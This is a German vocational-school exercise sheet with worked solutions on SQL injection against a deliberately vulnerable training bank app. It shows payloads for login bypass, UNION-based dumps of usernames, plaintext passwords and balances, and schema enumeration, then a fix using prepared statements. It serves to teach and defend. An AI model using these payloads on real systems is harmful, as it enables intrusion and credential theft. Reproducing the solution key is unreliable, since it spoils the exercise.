<!-- Export: Diese Datei direkt als PDF exportieren -> sql_injection_loesung.pdf (mit Lösung). Die Angabe ohne Lösung entsteht aus sql_injection_angabe.md. Nur diese Datei bearbeiten. -->

# SQL-Injection – HTL-Rankweil-Bank

> **Abgabe:**
> - Markdown-File über Teams.
> - Erkläre jeden Schritt: Was hast du eingegeben, wie sieht die entstandene Abfrage aus und warum funktioniert es?

> **Grundlage:** Skriptum `65_Relationale_Anfragesprachen_SQL_Injection.md`.

# 1. Aufgabe – Lernskript

:::assignment
Füge die folgenden Überschriften in deine Markdown-Datei ein und erarbeite den Inhalt dazu selbstständig. Dies wird dein eigenes Lernskript, also achte auf eine vollständige, gut dargestellte und strukturierte Ausarbeitung!

1. **Was ist SQL und wie funktioniert es?**
2. **Was ist SQL-Injection?**
3. **Wie funktioniert eine SQL-Injection?**
4. **Typen von SQL-Injection-Angriffen** (z. B. *Union-Based*, *Error-Based*, *Blind SQL Injection*)
5. **Warum ist SQL-Injection gefährlich?**
6. **Beispiele für SQL-Injection**
7. **Wie kann man sich vor SQL-Injection schützen?**
8. **Bekannte Vorfälle von SQL-Injection-Angriffen**
:::

# 2. Aufgabe – Einbruch in die HTL-Bank

:::warning
Probiere SQL-Injection **nur** an dieser Übungsanwendung aus. Gegen fremde Systeme ist sie strafbar (§ 118a StGB).
:::

:::assignment
Brich in die [HTL-Bank](https://lumpy-front-run.anvil.app/) ein und löse die folgenden Level. Es gibt (mindestens) die Tabellen `Users` und `Balances`. Weitere Tabellen musst du selbst finden.

Dokumentiere für **jedes** Level: deine Eingabe, die entstandene SQL-Abfrage und eine Erklärung, warum sie funktioniert.
:::

## Level 1 – Einloggen ohne Zugangsdaten

:::assignment
Logge dich über SQL-Injection ein, ohne einen Usernamen oder ein Passwort zu kennen.
:::

<div class="solution">

**Lösung:**

Eingabe im Feld *Username* (Passwort beliebig): `' or '1'='1' --`

Die Abfrage lautet dann:

```sql
SELECT username FROM Users WHERE username = '' or '1'='1' --' AND password = 'x'
```

- Das erste `'` schließt den Text `username = ''`.
- `or '1'='1'` ist eine Tautologie – die Bedingung ist für jede Zeile wahr.
- `--` macht den Rest (`' AND password = …`) zum Kommentar. Die Passwortprüfung entfällt.

Die Startseite prüft danach noch, ob die Eingaben **exakt** zu einem Datensatz passen. Das tun sie nicht, also wirst du auf eine zweite Login-Seite weitergeleitet. Dort funktioniert dieselbe Eingabe noch einmal und du kommst auf die Kontoseite.

*Ohne* `--` funktioniert es nur, wenn man die Eingabe `' or '1'='1` in **beide** Felder schreibt: `AND` bindet stärker als `OR`, also wäre sonst `'1'='1' AND password = '…'` falsch.

</div>

## Level 2 – Einloggen als bestimmter User

:::assignment
Logge dich als User `frodo` ein, ohne sein Passwort zu kennen. Schaffst du es auch beim **gesperrten** User `gollum`? Was verrät dir das über die Abfrage auf der zweiten Login-Seite?
:::

<div class="solution">

**Lösung:**

Eingabe im Feld *Username*: `frodo' --` (Passwort leer oder beliebig).

```sql
SELECT username FROM Users WHERE username = 'frodo' --' AND password = '' AND isActive=1
```

`--` schneidet die Passwortprüfung **und** die Bedingung `AND isActive=1` ab. Deshalb klappt es auch mit `gollum' --`, obwohl sein Account gesperrt ist (`isActive = 0`). Mit dem *richtigen* Passwort `MeinSchatz` wird `gollum` dagegen abgewiesen – nur die Injection umgeht die Sperre.

Merke: Jede Bedingung **nach** der Injektionsstelle lässt sich mit `--` entfernen.

</div>

## Level 3 – Alle Kontostände

:::assignment
Du bist eingeloggt. In der Adresszeile steht ein Parameter `accountno`. Finde den Kontostand **jedes** Users heraus.
:::

<div class="solution">

**Lösung:**

In der URL wird der Wert von `accountno` durch `1 OR 1` ersetzt (Leerzeichen kodiert der Browser selbst).

```sql
SELECT balance FROM Balances WHERE accountno = 1 OR 1
```

`accountno` ist eine **Zahl**, steht also ohne Anführungszeichen in der Abfrage – man kann direkt Code anhängen (Skript 4.0). `OR 1` ist immer wahr, also liefert die Abfrage alle Zeilen der Tabelle `Balances`.

</div>

## Level 4 – Alle Usernamen

:::assignment
Finde die Usernamen **aller** User heraus. Es wird nur eine Spalte angezeigt.
:::

<div class="solution">

**Lösung:**

`accountno` = `1 OR 1 UNION SELECT username FROM Users`

```sql
SELECT balance FROM Balances WHERE accountno = 1 OR 1 UNION SELECT username FROM Users
```

`UNION` hängt das Ergebnis einer zweiten Abfrage an. Beide `SELECT`s müssen **gleich viele Spalten** haben – hier je eine. Die Seite zeigt nur die erste Spalte an, also landen die Usernamen in der Liste der Kontostände.

</div>

## Level 5 – Die Datenbank erkunden

:::assignment
Du kennst `Users` und `Balances`. Welche **Tabellen** gibt es noch? Und welche **Spalten** hat `Users`?
:::

<div class="solution">

**Lösung:**

`accountno` = `1 OR 1 UNION SELECT name FROM sqlite_master WHERE type='table'`

Alle Tabellennamen stehen in der Systemtabelle `sqlite_master`. Es gibt zusätzlich `Transactions` und `Tresor`.

Die Spalten einer Tabelle stehen im `CREATE`-Befehl:

`accountno` = `1 OR 1 UNION SELECT sql FROM sqlite_master WHERE name='Users'`

Ergebnis: `Users` hat die Spalten `accountno`, `username`, `password`, `isActive` und `role`.

</div>

## Level 6 – Der Admin

:::assignment
Finde **Username und Passwort des Admins** heraus. Logge dich danach ganz regulär (ohne Injection) als Admin ein. Was passiert?
:::

<div class="solution">

**Lösung:**

`accountno` = `0 UNION SELECT username || '|' || password FROM Users WHERE role='admin'`

```sql
SELECT balance FROM Balances WHERE accountno = 0 UNION SELECT username || '|' || password FROM Users WHERE role='admin'
```

- `accountno = 0` liefert im ersten Teil keine Zeile, es bleibt nur das Ergebnis des `UNION`.
- `||` verbindet zwei Spalten zu **einer** Zeile (nötig, weil nur eine Spalte angezeigt wird).
- Die Spalte `role` kennst du aus Level 5.

Ergebnis: `davidProf|kannNichtCoden`. Mit diesen Daten auf der Startseite eingeloggt erscheint die Erfolgsmeldung für Admins. Sie erscheint **nicht**, wenn man den Admin nur per Injection einloggt, denn die Seite prüft den echten Login.

</div>

## Level 7 – Alles auf einmal

:::assignment
Gib **Username, Passwort und Kontostand** jedes Users aus, jeweils in **einer** Zeile.
:::

<div class="solution">

**Lösung:**

`accountno` = `0 UNION SELECT Users.username || '|' || Users.password || '|' || Balances.balance FROM Balances JOIN Users ON Balances.accountno = Users.accountno`

Die Daten stehen in zwei Tabellen. Der `JOIN` verbindet sie über die Kontonummer, `||` packt drei Spalten in eine. Ergebnis, z. B.: `glorfindel|Unsterblicher|7500`.

</div>

## Level 8 – Der Tresor

:::assignment
Im Kontoauszug gibt es eine **Suche** nach dem Verwendungszweck. Hier ist die Eingabe **Text**. Lies mit ihr den Code aus der geheimen Tabelle aus.
:::

<div class="solution">

**Lösung:**

Eingabe in die Suche: `x%' UNION SELECT code FROM Tresor --`

```sql
SELECT verwendungszweck FROM Transactions WHERE accountno = 123 AND verwendungszweck LIKE '%x%' UNION SELECT code FROM Tresor --%'
```

- `x%'` schließt den Text vorzeitig (das `%` gehört zum `LIKE`).
- `UNION SELECT code FROM Tresor` hängt die fremde Tabelle an. Der Tabellenname stammt aus Level 5.
- `--` entfernt das übrig gebliebene `%'`.

Ergebnis: `HTL-4711-GOLD`.

Unterschied zu Level 3 bis 7: Bei **Text** muss man erst mit `'` ausbrechen und am Ende den Rest mit `--` abschneiden.

</div>

# 3. Aufgabe – Die Bank absichern

:::assignment
Nach dem Einbruch bekommst du die Datei `server_code/Backend.py` der Bank. Mache **alle** Funktionen sicher gegen SQL-Injection. Funktionsnamen, Parameter und Rückgaben bleiben gleich, damit der Rest der App unverändert läuft.

1. Welche Funktionen sind angreifbar? Welche Eingaben sind **Text**, welche **Zahlen**?
2. Schreibe alle Abfragen mit Prepared Statements (`?`).
3. Welche **zusätzlichen** Maßnahmen aus dem Skript (Abschnitt 6.0) kannst du ergänzen?
4. Wiederhole deine Angriffe aus Aufgabe 2. Was passiert jetzt?
5. Dokumentiere, was du geändert hast und warum. Welche Schwachstelle bleibt trotzdem, wenn Passwörter im Klartext gespeichert sind?
:::

<div class="solution">

**Lösung:** Die vollständige Musterlösung steht in `loesung/Backend_sicher.py`.

**Angreifbar** sind alle Funktionen mit f-String: `get_user_simple`, `get_user_simple_2`, `check_exact_login`, `get_accountno`, `get_session_role`, `get_balance`, `search_transactions`. Text sind `username`, `password` und der Suchbegriff, die Zahl ist `accountno`.

**Prepared Statements:**

```python
# vorher
query = f"SELECT balance FROM Balances WHERE accountno = {accountno}"
conn.execute(query)

# nachher
conn.execute("SELECT balance FROM Balances WHERE accountno = ?", (nr,))
```

Bei der Suche gehört das `%` zum **Wert**, nicht zum SQL-Text: `LIKE ?` mit `(nr, f"%{term}%")`.

**Zusätzliche Maßnahmen** (ergänzend, **kein** Ersatz):

| Maßnahme | Umsetzung |
|---|---|
| Eingaben prüfen | `accountno` wird mit `int(...)` geprüft und sonst abgelehnt |
| Keine internen Fehlermeldungen | Der Client bekommt nur „Interner Fehler“. Der SQL-Fehler geht ins Log (`print`) |
| Query nicht mehr anzeigen | Die Query-Anzeige ist nur im Lernbeispiel sinnvoll |

**Gegenprobe:** Alle Angriffe aus Level 1 bis 8 laufen ins Leere. Die Eingabe wird als Daten behandelt, z. B. wird nach einem User gesucht, der wörtlich `' or '1'='1' --` heißt.

**Offene Schwachstelle:** Passwörter stehen im Klartext in der Datenbank. Wer die Datei oder per anderem Fehler die Tabelle `Users` sieht, kennt alle Passwörter. Besser: nur einen **Hash** (mit Salt, z. B. bcrypt oder Argon2) speichern und beim Login den Hash vergleichen. Das ist die Grundlage der Authentifizierungs-Kapitel.

Die Datei `tests/test_injection.py` prüft automatisch, dass alle Level beim unsicheren Backend gelingen und bei der sicheren Lösung scheitern.

</div>

# Zusatz – Offline-Variante mit Flask

:::info
Ohne Internet gibt es denselben Einbruch als lokalen Flask-Server (`sql_injection_angabe/start_server.py`, Port 5001) mit denselben Tabellen und Daten. Auch dort gilt: einloggen, alle User samt Kontostand finden und das Admin-Passwort herausfinden. Als Beweis meldet der Server „Congratulations“, sobald man sich regulär als Admin anmeldet. Aufgabe 3 (absichern) funktioniert analog, die „echte“ Implementation liegt in `sql_injection_server.py`.
:::
